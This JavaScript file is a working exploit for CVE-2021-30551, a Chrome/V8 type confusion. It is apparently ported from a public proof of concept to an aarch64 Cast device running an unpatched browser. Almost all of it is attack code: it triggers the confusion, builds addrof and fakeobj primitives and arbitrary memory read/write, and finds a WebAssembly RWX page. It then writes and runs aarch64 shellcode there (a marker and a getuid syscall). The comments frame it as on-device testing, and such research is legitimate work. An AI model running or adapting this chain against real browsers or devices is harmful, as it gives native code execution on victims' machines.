// t30551.js — CVE-2021-30551: HTMLEmbedElement property-interceptor type
// confusion (Sergei Glazunov, P0, exploited in the wild by Candiru).
// Fixed in Chrome 91.0.4472.101; this device runs Chrome 90.0.4430.225
// (V8 9.0.257.39) => the bug is PRESENT.
//
// Port of r4j0x00's full-exploit gist (x86-64, Chrome ~91) to the Cast
// renderer:
//   * report() instead of console.log, staged so partial results survive a
//     renderer death (a crash loses un-flushed reports).
//   * aarch64 shellcode (marker + getuid) instead of the gist's x86-64.
//   * RWX offset: the gist reads instance+0x68; 9.0 may differ, so scan
//     +0x10..0x80 and try each candidate slot as the code-page base.
//
// Trigger: HTMLEmbedElement's property interceptor may run user JS
// synchronously mid-store; SetPropertyInternal misses the property the
// interceptor defined -> AddDataProperty redefines it -> the receiver keeps
// a raw value that doesn't match its field map -> TurboFan drops the map
// check -> object_2.corrupted_prop is read as new_arr's doubles.
(function () {
  function rep(k, v) { try { report('test:t30551:' + k, v); } catch (e) {} }
  function hex(n) { try { return Number(n).toString(16); } catch (e) { return String(n); } }

  // ---- ftoi/itof (gist verbatim) -----------------------------------------
  var buf = new ArrayBuffer(8);
  var f64_buf = new Float64Array(buf);
  var u64_buf = new Uint32Array(buf);
  function ftoi(val) { f64_buf[0] = val; return BigInt(u64_buf[0]) + (BigInt(u64_buf[1]) << 32n); }
  function itof(val) { u64_buf[0] = Number(val & 0xffffffffn); u64_buf[1] = Number(val >> 32n); return f64_buf[0]; }

  // ---- A. wasm sanity (stock body: main() === 42) -------------------------
  var code = new Uint8Array([
    0, 97, 115, 109, 1, 0, 0, 0,
    1, 133, 128, 128, 128, 0, 1, 96, 0, 1, 127,
    3, 130, 128, 128, 128, 0, 1, 0,
    4, 132, 128, 128, 128, 0, 1, 112, 0, 0,
    5, 131, 128, 128, 128, 0, 1, 0, 1,
    6, 129, 128, 128, 128, 0, 0,
    7, 145, 128, 128, 128, 0, 2, 6, 109, 101, 109, 111, 114, 121, 2, 0,
    4, 109, 97, 105, 110, 0, 0,
    10, 138, 128, 128, 128, 0, 1, 132, 128, 128, 128, 0, 0, 65, 42, 11
  ]);
  var module, instance, main;
  try {
    module = new WebAssembly.Module(code);
    instance = new WebAssembly.Instance(module);
    main = instance.exports.main;
    rep('A_wasm', { mainReturns: main() });
  } catch (e) { rep('A_wasm', { error: String(e) }); return; }

  // ---- B. the embed trigger (gist verbatim + fired diagnostic) ------------
  var embedsFired = 0;
  var orderLog = [];
  global_object = {};
  function setPropertyViaEmbed(object, value, handler, attach) {
    var embed = document.createElement('embed');
    embed.onload = function () { embedsFired++; handler(); };
    embed.type = 'text/html';
    Object.setPrototypeOf(global_object, embed);
    if (attach) document.body.appendChild(embed);
    orderLog.push(embedsFired);   // fired-count right after appendChild, BEFORE the store
    object.corrupted_prop = value;
    if (attach) embed.remove();
  }
  function createCorruptedPair(value_1, value_2, attach) {
    var object_1 = { __proto__: global_object };
    object_1.regular_prop = 1;
    setPropertyViaEmbed(object_1, value_2, function () {
      Object.setPrototypeOf(global_object, null);
      object_1.corrupted_prop = value_1;
    }, attach);
    var object_2 = { __proto__: global_object };
    object_2.regular_prop = 1;
    setPropertyViaEmbed(object_2, value_2, function () {
      Object.setPrototypeOf(global_object, null);
      object_2.corrupted_prop = value_1;
      object_1.regular_prop = 1.1;
    }, attach);
    return [object_1, object_2];
  }

  var array = [1.1];
  array.prop = 1;
  var pair;
  try { pair = createCorruptedPair(array, 5.8636505369363415e-270, true); }
  catch (e) { rep('B_trigger', { error: String(e) }); return; }
  var object_1 = pair[0], object_2 = pair[1];

  // End state of the corrupted pair, before any warmup.
  rep('B0_endstate', {
    o1_type: typeof object_1.corrupted_prop,
    o1_isArr: Array.isArray(object_1.corrupted_prop),
    o1_num: (typeof object_1.corrupted_prop === 'number') ? object_1.corrupted_prop : null,
    o2_type: typeof object_2.corrupted_prop,
    o2_isArr: Array.isArray(object_2.corrupted_prop),
    o2_num: (typeof object_2.corrupted_prop === 'number') ? object_2.corrupted_prop : null,
    value2_bits: hex(ftoi(5.8636505369363415e-270))
  });

  function jit(object, idx, value) {
    if (value) object.corrupted_prop[idx] = value;
    return object.corrupted_prop[idx];
  }
  rep('B0_warm0', { firstJitReturns: jit(object_1, 0, 1.1) });
  for (var i = 0; i < 100000; i++) jit(object_1, 0, 1.1);

  var new_arr = [13.37, 13.38];
  var obj_arr = [{}, 1234];
  var idx = -1;
  for (i = 0; i < 20000; i++) {
    if (jit(object_2, i, 0) === 13.37) { idx = i; break; }
  }
  rep('B_trigger', {
    embedsFired: embedsFired,
    firedAtAppend: orderLog.slice(), // fired-count at each appendChild, pre-store
    idx: idx,                        // confusion offset (alias into new_arr)
    jit2_head: [0, 1, 2, 3, 4, 5, 6, 7].map(function (k) { return jit(object_2, k, 0); })
  });
  if (idx < 0) {
    // V2: embed never attached to the document — does the interceptor still
    // fire mid-store, and does the confusion appear?
    var v2;
    try {
      embedsFired = 0; orderLog = [];
      var pair2 = createCorruptedPair(array, 5.8636505369363415e-270, false);
      for (i = 0; i < 100000; i++) jit(pair2[0], 0, 1.1);
      var idx2v = -1;
      for (i = 0; i < 20000; i++) { if (jit(pair2[1], i, 0) === 13.37) { idx2v = i; break; } }
      v2 = { embedsFired: embedsFired, o1_type: typeof pair2[0].corrupted_prop,
             o2_type: typeof pair2[1].corrupted_prop, idx: idx2v };
    } catch (e) { v2 = { error: String(e) }; }
    rep('FATAL', { why: 'no confusion: jit(object_2) never sees 13.37', v2_unattached: v2 });
    return;
  }

  // ---- B2. relative r/w: leak + float-array map (gist verbatim) -----------
  var leak, float_array_map;
  try {
    leak = ftoi(jit(object_2, idx + 3, 0));
    float_array_map = jit(object_2, idx + 2, 0);
    jit(object_2, idx + 3, itof(leak + (1337n << 32n)));
    rep('B2_leak', { leak: hex(leak), mapType: typeof float_array_map });
  } catch (e) { rep('B2_leak', { error: String(e) }); return; }

  // ---- C. find the addrof slot (gist: scan for obj_arr[1]'s Smi 1234<<1) --
  var idx2 = -1;
  for (i = 0; i < 200; i++) {
    if ((ftoi(new_arr[i]) >> 32n) === 2468n) { idx2 = i; break; }
  }
  if (idx2 < 0) {
    // 9.0/aarch64 heap layout may differ: dump new_arr's OOB view so we can
    // locate obj_arr[0]'s slot by hand next run.
    var dump = [];
    for (i = 0; i < 24; i++) { try { dump.push(hex(ftoi(new_arr[i]))); } catch (e) { dump.push('?'); } }
    rep('C_find', { idx2: -1, dump: dump });
    return;
  }
  rep('C_find', { idx2: idx2 });

  function addrof(k) { obj_arr[0] = k; return ftoi(new_arr[idx2]) & 0xffffffffn; }
  function fakeobj(k) { new_arr[idx2] = itof(k); return obj_arr[0]; }

  // Sanity: addrof must give an odd (tagged) 32-bit compressed pointer, and
  // fakeobj(addrof(x)) must round-trip.
  var instAddr = addrof(instance);
  var roundTrip = (fakeobj(instAddr) === instance);
  rep('C_addr', { instanceAddr: hex(instAddr), tagged: (instAddr % 2n === 1n),
                  roundTrip: roundTrip });

  // ---- D. fake-array absolute r/w + RWX page ------------------------------
  var arr2 = [float_array_map, 1.2, 2.3, 3.4];
  var fake;
  try {
    fake = fakeobj(addrof(arr2) + 0x20n);
  } catch (e) { rep('D_fake', { error: String(e) }); return; }

  function arbread(addr) {
    if (addr % 2n === 0n) addr += 1n;
    arr2[1] = itof((2n << 32n) + addr - 8n);
    return fake[0];
  }
  function arbwrite(addr, val) {
    if (addr % 2n === 0n) addr += 1n;
    arr2[1] = itof((2n << 32n) + addr - 8n);
    fake[0] = itof(val);
  }

  // Scan the instance for the RWX code pointer (+0x68 per the gist, but 9.0
  // may differ — try every slot).
  var candidates = [];
  try {
    for (var off = 0x10; off <= 0x80; off += 8) {
      try { candidates.push({ off: off, val: ftoi(arbread(instAddr + BigInt(off))) }); }
      catch (e) { candidates.push({ off: off, val: null }); }
    }
    rep('D_rwx_scan', candidates.map(function (c) {
      return { off: '0x' + c.off.toString(16), val: c.val === null ? null : hex(c.val) };
    }));
  } catch (e) { rep('D_rwx_scan', { error: String(e) }); return; }

  // aarch64 shellcode (verified encodings, same as t30632.js):
  var MARKER = [0xE0, 0xDD, 0x97, 0x52, 0xC0, 0x03, 0x5F, 0xD6];          // mov w0,#0xBEEF; ret
  var GETUID = [0xC8, 0x15, 0x80, 0x52, 0x01, 0x00, 0x00, 0xD4,
                0xC0, 0x03, 0x5F, 0xD6];                                   // mov w8,#174; svc #0; ret

  function writeShellcode(base, bytes) {
    for (var k = 0; k < bytes.length; k += 8) {
      var chunk = 0n;
      for (var j = Math.min(8, bytes.length - k) - 1; j >= 0; j--) {
        chunk = (chunk << 8n) | BigInt(bytes[k + j]);
      }
      arbwrite(base + BigInt(k), chunk);
    }
  }

  // Try each candidate slot as the code-page base (gist's +0x68 first).
  var ordered = candidates.filter(function (c) { return c.val !== null; });
  ordered.sort(function (a, b) {
    var pa = (a.off === 0x68 ? -1 : 0), pb = (b.off === 0x68 ? -1 : 0);
    return pa - pb;
  });
  for (i = 0; i < ordered.length; i++) {
    var c = ordered[i];
    try {
      writeShellcode(c.val, MARKER);
      var r = main();
      rep('D_marker', { off: '0x' + c.off.toString(16), base: hex(c.val),
                        mainReturns: r, ok: r === 0xBEEF });
      if (r === 0xBEEF) {
        writeShellcode(c.val, GETUID);
        try { rep('D_getuid', { uid: main(), off: '0x' + c.off.toString(16) }); }
        catch (e2) { rep('D_getuid', { error: String(e2) }); }
        break;
      }
    } catch (e) {
      rep('D_marker', { off: '0x' + c.off.toString(16), error: String(e) });
    }
  }
})();